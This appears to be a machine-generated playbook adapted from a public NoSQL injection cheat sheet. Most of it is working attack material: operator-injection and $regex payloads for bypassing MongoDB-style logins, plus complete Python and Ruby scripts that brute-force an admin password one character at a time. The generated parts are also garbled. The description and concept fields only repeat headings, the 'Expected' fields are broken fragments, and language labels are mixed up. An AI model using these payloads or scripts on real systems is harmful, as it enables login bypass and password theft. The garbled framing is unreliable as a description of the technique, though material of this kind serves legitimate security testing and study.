# NoSQL Injection

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-8F795025765604FB`
> Repository: swisskyrepo/PayloadsAllTheThings
> Original path: NoSQL Injection/README.md
> Source: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/NoSQL%20Injection/README.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

Tools Methodology Operator Injection Authentication Bypass Extract Length Information Extract Data Information WAF and Filters Blind NoSQL POST with JSON Body POST with urlencoded Body GET Labs References

## Concept

Tools Methodology Operator Injection Authentication Bypass Extract Length Information Extract Data Information WAF and Filters Blind NoSQL POST with JSON Body POST with urlencoded Body GET Labs References

## Objective

Reproduce the documented solution for NoSQL Injection and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Operator Injection
- Operator Injection (command 2)
- Extract Length Information
- Extract Data Information

## Tools

burpsuite, python

## Phases

### exploitation: Operator Injection

Example: A web application has a product search feature An attacker can inject a NoSQL query: { "$gt": 0 }. Instead of returning a specific product, the database returns all products with a price greater than zero, leaking data.

```js
db.products.find({ "price": userInput })
```

**Expected:** returning a specific product, the database returns all products with a price greater than zero, leaking data.

### exploitation: Operator Injection (command 2)

Example: A web application has a product search feature An attacker can inject a NoSQL query: { "$gt": 0 }. Instead of returning a specific product, the database returns all products with a price greater than zero, leaking data.

```js
db.products.find({ "price": { "$gt": 0 } })
```

**Expected:** returning a specific product, the database returns all products with a price greater than zero, leaking data.

### exfiltration: Extract Length Information

Inject a payload using the $regex operator. The injection will work when the length is correct.

```bash
username[$ne]=toto&password[$regex]=.{1}
username[$ne]=toto&password[$regex]=.{3}
```

### exfiltration: Extract Data Information

Extract data with "$regex" query operator. HTTP data username[$ne]=toto&password[$regex]=m.{2} username[$ne]=toto&password[$regex]=md.{1} username[$ne]=toto&password[$regex]=mdp username[$ne]=toto&password[$regex]=m.* username[$ne]=toto&password[$regex]=md.* JSON data {"username": {"$eq": "admin"}, "password": {"$regex": "^m" }} {"username": {"$eq": "admin"}, "password": {"$regex": "^md" }} {"username": {"$eq": "admin"}, "password": {"$regex": "^mdp" }} Extract data with "$in" query operator.

**Expected:** {"username":{"$in":["Admin", "4dm1n", "admin", "root", "administrator"]},"password":{"$gt":""}}

### analysis: WAF and Filters

Remove pre-condition: In MongoDB, if a document contains duplicate keys, only the last occurrence of the key will take precedence. In this case, the final value of "id" will be "100".

**Expected:** {"id":"10", "id":"100"}

### analysis: POST with JSON Body

Python script:

```python
import requests
import urllib3
import string
import urllib
urllib3.disable_warnings()

username="admin"
password=""
u="http://example.org/login"
headers={'content-type': 'application/json'}

while True:
    for c in string.printable:
        if c not in ['*','+','.','?','|']:
            payload='{"username": {"$eq": "%s"}, "password": {"$regex": "^%s" }}' % (username, password + c)
            r = requests.post(u, data = payload, headers = headers, verify = False, allow_redirects = False)
            if 'OK' in r.text or r.status_code == 302:
                print("Found one more char : %s" % (password+c))
                password += c
```

### analysis: POST with urlencoded Body

Python script:

```python
import requests
import urllib3
import string
import urllib
urllib3.disable_warnings()

username="admin"
password=""
u="http://example.org/login"
headers={'content-type': 'application/x-www-form-urlencoded'}

while True:
    for c in string.printable:
        if c not in ['*','+','.','?','|','&','$']:
            payload='user=%s&pass[$regex]=^%s&remember=on' % (username, password + c)
            r = requests.post(u, data = payload, headers = headers, verify = False, allow_redirects = False)
            if r.status_code == 302 and r.headers['Location'] == '/dashboard':
                print("Found one more char : %s" % (password+c))
                password += c
```

### analysis: GET

Python script: Ruby script:

```python
import requests
import urllib3
import string
import urllib
urllib3.disable_warnings()

username='admin'
password=''
u='http://example.org/login'

while True:
  for c in string.printable:
    if c not in ['*','+','.','?','|', '#', '&', '$']:
      payload=f"?username={username}&password[$regex]=^{password + c}"
      r = requests.get(u + payload)
      if 'Yeah' in r.text:
        print(f"Found one more char : {password+c}")
        password += c
```

### analysis: GET (command 2)

Python script: Ruby script:

```ruby
require 'httpx'

username = 'admin'
password = ''
url = 'http://example.org/login'
# CHARSET = (?!..?~).to_a # all ASCII printable characters
CHARSET = [*'0'..'9',*'a'..'z','-'] # alphanumeric + '-'
GET_EXCLUDE = ['*','+','.','?','|', '#', '&', '$']
session = HTTPX.plugin(:persistent)

while true
  CHARSET.each do |c|
    unless GET_EXCLUDE.include?(c)
      payload = "?username=#{username}&password[$regex]=^#{password + c}"
      res = session.get(url + payload)
      if res.body.to_s.match?('Yeah')
        puts "Found one more char : #{password + c}"
        password += c
      end
    end
  end
end
```

## Source

- Repository: `swisskyrepo/PayloadsAllTheThings`
- Path: `NoSQL Injection/README.md`
- Commit: `08ea40e77db3f42ef8f20c65196f3936a19b6c86`
- URL: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/NoSQL%20Injection/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
